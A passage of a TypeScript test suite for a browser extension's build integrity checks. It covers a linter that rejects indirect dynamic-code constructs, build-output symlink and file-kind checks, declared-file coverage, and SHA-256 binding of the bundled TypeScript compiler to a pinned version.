    const src = compiler().replace(SC_HELPER, "function f_e(e,t,n,r){n('x');e.delete(t,r)}function OA(e){return e}");
    expect(lint(src).join("\n")).toContain("destructured constructor member");
  });
  it.each([
    ["returns it", "function f_e(e,t,n,r){return n}"],
    ["aliases it", "function f_e(e,t,n,r){var z=n;e.delete(t,r)}"],
    ["spreads it", "function f_e(e,t,n,r){e.go(...[n]);e.delete(t,r)}"],
    ["constructs with it", "function f_e(e,t,n,r){new n();e.delete(t,r)}"],
    ["tags with it", "function f_e(e,t,n,r){n`x`;e.delete(t,r)}"],
    ["has no such function", ""],
    [
      "has a second function of the same name that returns it",
      "function f_e(e,t,n,r){e.go(n,r)}function f_e(e,t,n,r){return n}",
    ],
  ])("rejects a site whose callee %s", (_n, helper) => {
    const src = compiler().replace(
      "function f_e(e,t,n,r){e.insertNodeAtConstructorStart(t,n,r),e.delete(t,r)}",
      helper,
    );
    expect(lint(src).join("\n")).toContain("destructured constructor member");
  });
  it("rejects a third reviewed-shaped direct site (count 2, expected 1)", () => {
    expect(lint(compiler(siteA().replace("ga", "gc"))).join("\n")).toContain(
      'typescript exemption "superCall-destructure-direct": found 2, expected 1',
    );
  });
  it("rejects a missing site (count 0, expected 1)", () => {
    const src = compiler().replace(siteB(), "");
    expect(lint(src).join("\n")).toContain('typescript exemption "superCall-destructure-parent": found 0, expected 1');
  });
  it("rejects a parent read that is called or assigned", () => {
    for (const use of ["l2(n,OA(a.parent()))&&f_e(e,t,a,o)", "a.parent=1;f_e(e,t,a,o)", "var q=a.parent;f_e(e,t,a,o)"])
      expect(lint(withSites(siteA(), siteB(use))).join("\n")).toContain("destructured constructor member");
  });
});

describe("N3: the build output holds only regular files and directories", () => {
  let root = "";
  const make = (): string => {
    root = fs.mkdtempSync(path.join(os.tmpdir(), "codebax-build-"));
    fs.mkdirSync(path.join(root, "chunks", "deep"), { recursive: true });
    fs.writeFileSync(path.join(root, "manifest.json"), "{}");
    fs.writeFileSync(path.join(root, "chunks", "o.js"), "1");
    fs.mkdirSync(path.join(root, "outside"));
    fs.writeFileSync(path.join(root, "outside", "secret.js"), "x");
    return root;
  };
  afterEach(() => {
    if (root !== "") fs.rmSync(root, { recursive: true, force: true });
    root = "";
  });

  it("accepts a clean tree", () => {
    const dir = make();
    expect(buildEntryProblems(listBuildEntries(dir))).toEqual([]);
    expect(
      listBuildEntries(dir)
        .filter((e) => e.kind === "file")
        .map((e) => e.path)
        .sort(),
    ).toEqual(["chunks/o.js", "manifest.json", "outside/secret.js"]);
  });
  it("reports a file symlink", () => {
    const dir = make();
    fs.symlinkSync(path.join(dir, "chunks", "o.js"), path.join(dir, "link.js"));
    expect(buildEntryProblems(listBuildEntries(dir))).toEqual(["the build output must not contain a symlink: link.js"]);
  });
  it("reports a directory symlink and does not follow it", () => {
    const dir = make();
    fs.symlinkSync(path.join(dir, "outside"), path.join(dir, "alias"));
    const entries = listBuildEntries(dir);
    expect(buildEntryProblems(entries)).toEqual(["the build output must not contain a symlink: alias"]);
    expect(entries.some((e) => e.path.startsWith("alias/"))).toBe(false);
  });
  it("reports a nested symlink", () => {
    const dir = make();
    fs.symlinkSync("../o.js", path.join(dir, "chunks", "deep", "n.js"));
    expect(buildEntryProblems(listBuildEntries(dir))).toEqual([
      "the build output must not contain a symlink: chunks/deep/n.js",
    ]);
  });
  it("reports a dangling symlink", () => {
    const dir = make();
    fs.symlinkSync(path.join(dir, "nowhere.js"), path.join(dir, "dangling.js"));
    expect(buildEntryProblems(listBuildEntries(dir)).length).toBe(1);
  });
  it("reports a special file kind from the pure function", () => {
    expect(buildEntryProblems([{ path: "p", kind: "other" }])).toEqual([
      "the build output must not contain a special file: p",
    ]);
  });
});

describe("N4: html, svg, wasm and json files are covered or declared", () => {
  const manifest = {
    background: { service_worker: "background.js" },
    content_scripts: [{ matches: ["https://github.com/*"], js: ["content-scripts/content.js"] }],
  };
  const known = [
    "manifest.json",
    "offscreen.html",
    "background.js",
    "content-scripts/content.js",
    "lazy.js",
    "chunks/o.js",
  ];
  it.each([
    "other.html",
    "x/page.HTM",
    "doc.xhtml",
    "img/logo.svg",
    "engine.wasm",
    "rules.json",
    "_locales/en/messages.json",
  ])("fails the undeclared file %s", (file) => {
    expect(uncoveredScriptFiles(manifest, ["/chunks/o.js"], [...known, file]).join("\n")).toContain(file);
  });
  it("accepts the declared offscreen.html and manifest.json", () => {
    expect(uncoveredScriptFiles(manifest, ["/chunks/o.js"], known)).toEqual([]);
  });
});

describe("identity binding to the bundled bytes (typescriptSourceReport)", () => {
  const good = (chunk = "chunks/o.js"): SourceReport => ({
    schema: 1,
    chunks: {
      [chunk]: {
        typescript: [{ path: "lib/typescript.js", sha256: TYPESCRIPT_PIN.librarySha256, bytes: 9 }],
        compilerLike: ["pkg:lib/typescript.js"],
      },
    },
  });

  it("binds a chunk that bundled exactly the pinned compiler module", () => {
    expect(bindBundledCompiler(good(), "chunks/o.js")).toEqual({
      sourceSha256: TYPESCRIPT_PIN.librarySha256,
      problems: [],
    });
  });

  it.each([
    ["no report", undefined],
    ["a null report", null],
    ["a malformed report", { schema: 2, chunks: {} }],
    ["a report for another chunk", good("chunks/other.js")],
    ["no typescript module", { schema: 1, chunks: { "chunks/o.js": { typescript: [], compilerLike: [] } } }],
    [
      "a second typescript module",
      {
        schema: 1,
        chunks: {
          "chunks/o.js": {
            typescript: [
              { path: "lib/typescript.js", sha256: "a", bytes: 1 },
              { path: "lib/tsserverlibrary.js", sha256: "b", bytes: 1 },
            ],
            compilerLike: ["pkg:lib/typescript.js", "pkg:lib/tsserverlibrary.js"],
          },
        },
      },
    ],
    [
      "another typescript file",
      {
        schema: 1,
        chunks: {
          "chunks/o.js": {
            typescript: [{ path: "lib/tsc.js", sha256: "a", bytes: 1 }],
            compilerLike: ["pkg:lib/tsc.js"],
          },
        },
      },
    ],
    [
      "a second compiler copy outside the package",
      {
        schema: 1,
        chunks: {
          "chunks/o.js": {
            typescript: [{ path: "lib/typescript.js", sha256: TYPESCRIPT_PIN.librarySha256, bytes: 1 }],
            compilerLike: ["pkg:lib/typescript.js", "file:vendor/ts.js"],
          },
        },
      },
    ],
    [
      "the compiler module not recognised as a compiler",
      {
        schema: 1,
        chunks: {
          "chunks/o.js": {
            typescript: [{ path: "lib/typescript.js", sha256: TYPESCRIPT_PIN.librarySha256, bytes: 1 }],
            compilerLike: [],
          },
        },
      },
    ],
  ])("refuses the binding for %s", (_n, report) => {
    const result = bindBundledCompiler(report, "chunks/o.js");
    expect(result.sourceSha256).toBeUndefined();
    expect(result.problems.length).toBeGreaterThan(0);
  });

  it("recognises a module that defines the compiler entry points, not one that calls them or a marker-only object", () => {
    expect(
      looksLikeCompiler("function createLanguageService(h){}\nfunction createSourceFile(a){}\nvar SyntaxKind={};"),
    ).toBe(true);
    expect(
      looksLikeCompiler("const s=ts.createLanguageService(host);ts.SyntaxKind.Identifier;ts.createSourceFile(a)"),
    ).toBe(false);
    expect(looksLikeCompiler(MARKERS)).toBe(false);
  });

  it.each([
    ["/r/node_modules/.pnpm/typescript@5.9.3/node_modules/typescript/lib/typescript.js", "lib/typescript.js"],
    ["C:\\r\\node_modules\\typescript\\lib\\typescript.js?v=1", "lib/typescript.js"],
    ["/r/node_modules/typescript/lib/tsc.js", "lib/tsc.js"],
  ])("maps %s into the package", (id, expected) => {
    expect(typescriptPackagePath(id)).toBe(expected);
  });
  it("does not treat other packages or app files as the typescript package", () => {
    expect(typescriptPackagePath("/r/node_modules/typescript-eslint/lib/x.js")).toBeUndefined();
    expect(typescriptPackagePath("/r/src/indexer/ts/host.ts")).toBeUndefined();
  });

  describe("the bundler plugin", () => {
    const tsId = "/r/node_modules/.pnpm/typescript@5.9.3/node_modules/typescript/lib/typescript.js";
    const compilerSource = "function createLanguageService(h){}\nfunction createSourceFile(a){}\nvar SyntaxKind={};";
    const run = (modules: [string, string][], chunkIds: string[], file = "chunks/o.js"): SourceReport => {
      const root = fs.mkdtempSync(path.join(os.tmpdir(), "codebax-report-"));
      try {
        const plugin = typescriptSourceReportPlugin();
        plugin.configResolved({ root });
        for (const [id, code] of modules) plugin.transform(code, id);
        plugin.generateBundle({}, { [file]: { type: "chunk", moduleIds: chunkIds }, "x.png": { type: "asset" } });
        return JSON.parse(
          fs.readFileSync(path.join(root, ".output-report", "typescript-sources.json"), "utf8"),
        ) as SourceReport;
      } finally {
        fs.rmSync(root, { recursive: true, force: true });
      }
    };

    it("records the source sha256 of the typescript module the chunk bundled and binds it", () => {
      const report = run([[tsId, compilerSource]], [tsId, "/r/src/a.ts"]);
      expect(report.chunks["chunks/o.js"]?.typescript).toEqual([
        { path: "lib/typescript.js", sha256: sha256Of(compilerSource), bytes: Buffer.byteLength(compilerSource) },
      ]);
      expect(bindBundledCompiler(report, "chunks/o.js").sourceSha256).toBe(sha256Of(compilerSource));
    });
    it("does not record a module the chunk did not bundle", () => {
      const report = run([[tsId, compilerSource]], ["/r/src/a.ts"]);
      expect(report.chunks["chunks/o.js"]).toEqual({ typescript: [], compilerLike: [] });
      expect(bindBundledCompiler(report, "chunks/o.js").problems.length).toBeGreaterThan(0);
    });
    it("flags a second compiler copy outside the package, which refuses the binding", () => {
      const vendored = "/r/vendor/ts-copy.js";
      const report = run(
        [
          [tsId, compilerSource],
          [vendored, compilerSource],
        ],
        [tsId, vendored],
      );
      expect(
        report.chunks["chunks/o.js"]?.compilerLike.some(
          (x) => x.startsWith("file:") && x.endsWith("vendor/ts-copy.js"),
        ),
      ).toBe(true);
      expect(bindBundledCompiler(report, "chunks/o.js").problems.join("\n")).toContain("compiler-like modules");
    });
    it("refuses the binding when the same module id was loaded with two different sources", () => {
      const root = fs.mkdtempSync(path.join(os.tmpdir(), "codebax-report-"));
      try {
        const id = "/r/node_modules/typescript/lib/typescript.js";
        const plugin = typescriptSourceReportPlugin();
        plugin.configResolved({ root });
        plugin.transform(compilerSource, id);
        plugin.transform(`${compilerSource}\n//other`, id);
        plugin.generateBundle({}, { "chunks/c.js": { type: "chunk", moduleIds: [id] } });
        const report = JSON.parse(
          fs.readFileSync(path.join(root, ".output-report", "typescript-sources.json"), "utf8"),
        ) as SourceReport;
        expect(report.chunks["chunks/c.js"]?.conflicts).toEqual([id]);
        expect(bindBundledCompiler(report, "chunks/c.js").problems.join("\n")).toContain("different sources");
      } finally {
        fs.rmSync(root, { recursive: true, force: true });
      }
    });
    it("records a changed compiler byte as a different hash that does not equal the pin", () => {
      const report = run([[tsId, `${compilerSource}\n//x`]], [tsId]);
      expect(bindBundledCompiler(report, "chunks/o.js").sourceSha256).not.toBe(TYPESCRIPT_PIN.librarySha256);
    });
  });

  describe("the lint refuses compiler exemptions without the byte binding", () => {
    const unbound: CompilerIdentity = { ...PIN };
    delete unbound.bundledSha256;
    const wrong: CompilerIdentity = { ...PIN, bundledSha256: "0".repeat(64) };
    const helperProbes = [
      "function f_e(e,t,n,r){Reflect.construct(n,['return 1'])}",
      "function f_e(e,t,n,r){Reflect.apply(n,null,['return 1'])}",
      "function f_e(e,t,n,r){g(n)}function g(x){x('code')()}",
      "function f_e(e,t,n,r){e.x(t,n,r)}var o={x(t,n,r){n('return 1')()}}",
      "function f_e(e,t,n,r){setTimeout(n,0)}",
      "function f_e(e,t,n,r){[1].map(n)}",
    ];
    const withHelper = (helper: string): string =>
      compiler().replace("function f_e(e,t,n,r){e.insertNodeAtConstructorStart(t,n,r),e.delete(t,r)}", helper);

    it("refuses every exemption when the bundled source is unbound or differs from the pin", () => {
      for (const id of [unbound, wrong]) {
        const out = lint(compiler(), id).join("\n");
        expect(out).toContain("does not match the pin");
        expect(out).toContain("destructured constructor member");
        expect(out).toContain('string "eval"');
      }
    });
    it.each(helperProbes)("refuses the reviewer's helper probe without the binding: %s", (helper) => {
      expect(lint(withHelper(helper), unbound).length).toBeGreaterThan(0);
      expect(lint(withHelper(helper), wrong).length).toBeGreaterThan(0);
    });
    it("refuses a marker-only fake chunk that carries the same fragments", () => {
      expect(lint(compiler(), unbound).length).toBeGreaterThan(0);
    });
  });
});
